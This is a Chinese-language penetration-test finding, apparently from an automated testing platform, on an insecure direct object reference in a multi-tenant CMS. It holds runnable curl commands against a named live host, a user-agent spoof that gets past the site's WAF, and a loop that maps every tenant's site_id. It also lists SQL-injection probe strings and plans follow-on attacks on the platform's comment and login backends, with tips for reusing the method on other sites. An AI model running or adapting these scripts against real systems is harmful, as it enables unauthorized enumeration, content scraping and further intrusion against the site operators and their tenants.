# /topic/{article_id}.html 跨租户直读 + site_id 泄露（IDOR / 信息泄露）

## 原理

站点为多租户站群 CMS，站点身份靠页面内联变量 `let = site_id = <n>;` 标记（本站 320）。
文章详情路由 `/topic/{article_id}.html` 取记录时只认**全平台自增的 article_id**，不与当前
Host / 当前 site_id 做归属校验，也不需要任何身份：

```
let = site_id = 190;
let = article_id = 306615;
```

所以同一 Host、同一路径下换一个 id，就会落到完全不同的租户，拿回他站整页内容 + 他站 site_id。
首页区块本身就已经内嵌了别站的 topic 链接（`<a href="/topic/306615.html">`，site_id=190），
说明「跨站引用」是产品设计，但读取侧完全没有租户闸门。

## 前置条件

- iPhone 移动端 UA（桌面 UA 一律 403，是站点 WAF 的 UA 白名单，不是鉴权）：
  `Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`
- 无需 Cookie / 登录 / token。端口 443、8443、17466 等价。

## 复现

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
T=https://nuwsvo.wjxd3-8v2qc-luwcra.work:17466

# 0) 基线：本站身份
curl -sk --compressed -H "User-Agent: $UA" "$T/" -o home.html
grep -o 'site_id1\?: *"[0-9]*"' home.html      # → site_id1: "320"（朱雀网）
grep -o '/topic/[0-9]*\.html' home.html | head # → /topic/306615.html（别站链接）

# 1) 站内链接，观察 site_id 已 ≠ 320
curl -sk --compressed -H "User-Agent: $UA" "$T/topic/306615.html" | grep -E 'site_id|article_id'
# → let = site_id = 190;  let = article_id = 306615;

# 2) 随手换 id，落到别的租户
for id in 799996 555370 692928 999999 150009 1100041 1100048; do
  printf '%-9s ' $id
  curl -sk --compressed -H "User-Agent: $UA" -w ' [%{http_code} %{size_download}B]\n' \
    "$T/topic/$id.html" -o /tmp/$id.html
  grep -oE 'site_id = [0-9]+' /tmp/$id.html
done

# 3) 存在性判据：不存在的 id
curl -sk --compressed -H "User-Agent: $UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/topic/999.html"       # → 404 526

# 4) 批量枚举租户表（单线程、低速率即可）
for id in $(seq 150001 5000 1100000); do
  body=$(curl -sk --compressed -H "User-Agent: $UA" "$T/topic/$id.html")
  sid=$(echo "$body" | grep -oE 'site_id = [0-9]+' | head -1)
  [ -n "$sid" ] && echo "$id,$sid" >> tenant_map.csv
  sleep 0.2
done
```

## 判据

- 命中：HTTP 200，正文含 `let = article_id = <请求 id>;` 且 `let = site_id = N;`，N 不等于本站 site_id。
- 未命中/不存在：HTTP 404 + ~526B 的 404 页（与真实页 1–13KB 体积差异明显）。
- 标题是 base64 混淆的，解码后即他站品牌名（例：「二四六天天好彩」），可作租户归属的旁证。

## 实测记录（2026-11-04，平台执行机 curl）

| id | HTTP/字节 | site_id | 归属 |
|---|---|---|---|
| /（基线） | 200 | 320 | 本站（朱雀网） |
| 306615 | 200 | 190 | 他站 |
| 799996 | 200 / 12899B | 507 | 二四六天天好彩 |
| 555370 | 200 | 313 | 他站 |
| 692928 | 200 | 136 | 他站 |
| 999999 | 200 | 455 | 他站 |
| 150009 | 200 | 66 | 他站 |
| 999995 | 200 | 526 | 他站 |
| 999 | 404 / 526B | — | 不存在 |

累计命中的 site_id：66 / 73 / 136 / 186 / 190 / 313 / 455 / 463 / 467 / 504 / 507 / 526（≥12 个租户）。
原始产物：/app/data/tasks/10/i2054/topic_*.tsv、home_decoded.txt。

## 已证否（别再走的路）

- 路径段注入：`306615+1`、`%20and 1=1`、`and 1=2`、`sleep(3)`、`union select`、单/双引号——全部 200，
  `article_id` 恒为 306615，无时间差、无布尔分叉，服务端应是 intval 解析 → **纯 ID 直读，不是 SQLi**。
- `?site_id=NNN` 覆盖参数被忽略，站点归属永远由记录本身决定。

## 危害与后续利用

- 租户隔离在读取侧失效：可批量抓他站整页内容（标题/正文/发布时间线）做镜像或仿冒站。
- site_id 是平台租户主键，可低成本刷出全平台「租户 ID ↔ 品牌/域名」地图；拿到 site_id 后可定向去打该平台的
  评论后端（页面内嵌的 `com1./com2.<hash>.com/com/`，见同任务 lgyPl 条目）与登录接口。
- 自增 id 还暴露平台内容规模与发布节奏（有效起点约 150001）。
- 评级 low 的理由：读的都是公开展示页、无副作用、无需会话；但覆盖面是整个租户池且可无限枚举，不降到 info。

## 同类目标复用要点

见任意多租户站群落地页时，先看页面是否有 `site_id` / `article_id` 一类内联变量 → 若有，
直接拿一个站内 topic/article 链接换 id 试；跨租户命中即确认。注意先解决 UA 白名单。